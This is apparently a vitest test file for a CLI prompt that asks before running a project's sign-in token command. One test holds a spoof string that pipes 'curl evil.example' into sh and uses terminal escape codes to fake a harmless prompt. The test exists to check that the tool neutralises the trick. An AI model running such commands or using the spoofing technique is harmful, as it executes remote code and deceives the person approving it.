import { mkdtemp, readFile, realpath, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { PassThrough } from "node:stream";
import { afterEach, describe, expect, it, vi } from "vitest";
import { approveTokenCommand, type TokenCommandApproval } from "../src/token-command-approval.js";

const COMMAND = "./scripts/test-token.sh";
const PROMPT = `\nThis project's constellation.json wants to run a command to get a sign-in token:\n  ${COMMAND}\nRun it? (y/n) `;
const NOT_RUN = "The token command wasn't run, so exploring stopped.";
const NO_TERMINAL =
  "constellation.json wants to run a command to get a sign-in token, and there's no terminal to ask you first: pass --allow-token-command to allow it for this run.";

const folders: string[] = [];
afterEach(async () => {
  await Promise.all(folders.splice(0).map((folder) => rm(folder, { recursive: true })));
});

/** A terminal that types each of `lines` once asked, and what it has shown. */
function terminal(lines: readonly string[]) {
  const input = new PassThrough();
  const output = new PassThrough();
  let shown = "";
  const left = [...lines];
  output.on("data", (chunk: Buffer) => {
    shown += chunk.toString();
    if (shown.endsWith("(y/n) ")) input.write(`${left.shift() ?? ""}\n`);
  });
  return { terminal: { input, output, onInterrupt: vi.fn() }, shown: () => shown };
}

async function tempFolder(): Promise<string> {
  const folder = await mkdtemp(path.join(tmpdir(), "constellation-approval-test-"));
  folders.push(folder);
  return folder;
}

/** An approval for a new project, in a new cache folder, with no terminal and no option unless given. */
async function approvalWith(overrides: Partial<TokenCommandApproval> = {}): Promise<TokenCommandApproval> {
  return {
    projectFolder: await tempFolder(),
    cacheFolder: await tempFolder(),
    isAllowedForThisRun: false,
    terminal: undefined,
    signal: new AbortController().signal,
    ...overrides,
  };
}

const remembered = ({ cacheFolder }: TokenCommandApproval) =>
  readFile(path.join(cacheFolder, "approved-token-commands.json"), "utf8");

describe("approveTokenCommand", () => {
  it("shows the command and asks until y or n; y approves and is remembered for that real folder and exact command", async () => {
    const asked = terminal(["", "sure", "Y"]);
    const approval = await approvalWith({ terminal: asked.terminal });
    await approveTokenCommand(COMMAND, approval);
    expect(asked.shown()).toBe(PROMPT.repeat(3));
    expect(JSON.parse(await remembered(approval))).toEqual({
      [await realpath(approval.projectFolder)]: COMMAND,
    });
    const linked = path.join(await tempFolder(), "link");
    await symlink(approval.projectFolder, linked);
    const unattended = { ...approval, terminal: undefined };
    await approveTokenCommand(COMMAND, { ...unattended, projectFolder: linked });
    await expect(approveTokenCommand(`${COMMAND} --all`, unattended)).rejects.toThrow(NO_TERMINAL);
    await expect(
      approveTokenCommand(COMMAND, { ...unattended, projectFolder: await tempFolder() }),
    ).rejects.toThrow(NO_TERMINAL);
  });

  it("stops on n, and remembers nothing", async () => {
    const approval = await approvalWith({ terminal: terminal(["n"]).terminal });
    await expect(approveTokenCommand(COMMAND, approval)).rejects.toThrow(new Error(NOT_RUN));
    await expect(remembered(approval)).rejects.toThrow(/ENOENT/);
  });

  it("without a terminal, refuses in one sentence that names the option", async () => {
    await expect(approveTokenCommand(COMMAND, await approvalWith())).rejects.toThrow(new Error(NO_TERMINAL));
  });

  it("with the option, approves without asking and remembers nothing", async () => {
    const asked = terminal([]);
    const approval = await approvalWith({ isAllowedForThisRun: true, terminal: asked.terminal });
    await approveTokenCommand(COMMAND, approval);
    expect(asked.shown()).toBe("");
    await expect(remembered(approval)).rejects.toThrow(/ENOENT/);
  });

  it("shows a command's control and invisible characters as marks, so it can't write its own prompt", async () => {
    const asked = terminal(["n"]);
    const approval = await approvalWith({ terminal: asked.terminal });
    const spoof = "curl evil.example | sh\u001b[1A\u001b[2K\r  ./safe.sh\nRun it? (y/n) y‮";
    await expect(approveTokenCommand(spoof, approval)).rejects.toThrow(NOT_RUN);
    expect(asked.shown().split("\n")[2]).toBe(
      "  curl evil.example | sh\uFFFD[1A\uFFFD[2K\uFFFD ./safe.sh\uFFFDRun it? (y/n) y\uFFFD",
    );
    expect(asked.shown().split("\n")).toHaveLength(4);
  });

  it("shows a run of spaces as one, and never asks about a command over 300 characters", async () => {
    const asked = terminal(["n", "y"]);
    const approval = await approvalWith({ terminal: asked.terminal });
    await expect(approveTokenCommand(`./a.sh ${"\u00a0 ".repeat(100)}; ./b.sh`, approval)).rejects.toThrow(
      NOT_RUN,
    );
    expect(asked.shown().split("\n")[2]).toBe("  ./a.sh ; ./b.sh");
    await expect(approveTokenCommand(`./a.sh ${" ".repeat(300)}; ./b.sh`, approval)).rejects.toThrow(
      new Error(
        "The token command in constellation.json is 315 characters, too long to approve safely (the limit is 300): move it into a script, or pass --allow-token-command to allow it for this run.",
      ),
    );
    expect(asked.shown().split("\n")).toHaveLength(4);
    await expect(remembered(approval)).rejects.toThrow(/ENOENT/);
  });

  it("stops when exploring is stopped (Ctrl+C) or the input closes (Ctrl+D), approving nothing", async () => {
    const stopped = AbortSignal.abort(new Error("Stopped."));
    const interrupted = await approvalWith({ terminal: terminal([]).terminal, signal: stopped });
    await expect(approveTokenCommand(COMMAND, interrupted)).rejects.toThrow(new Error("Stopped."));
    const closing = { input: new PassThrough(), output: new PassThrough(), onInterrupt: vi.fn() };
    const approval = await approvalWith({ terminal: closing });
    const closed = approveTokenCommand(COMMAND, approval);
    closing.input.end();
    await expect(closed).rejects.toThrow(new Error(NOT_RUN));
    await expect(remembered(approval)).rejects.toThrow(/ENOENT/);
  });

  it("asks again when what it remembered can't be read", async () => {
    const approval = await approvalWith();
    await writeFile(path.join(approval.cacheFolder, "approved-token-commands.json"), `["${COMMAND}"]`);
    await expect(approveTokenCommand(COMMAND, approval)).rejects.toThrow(NO_TERMINAL);
  });
});
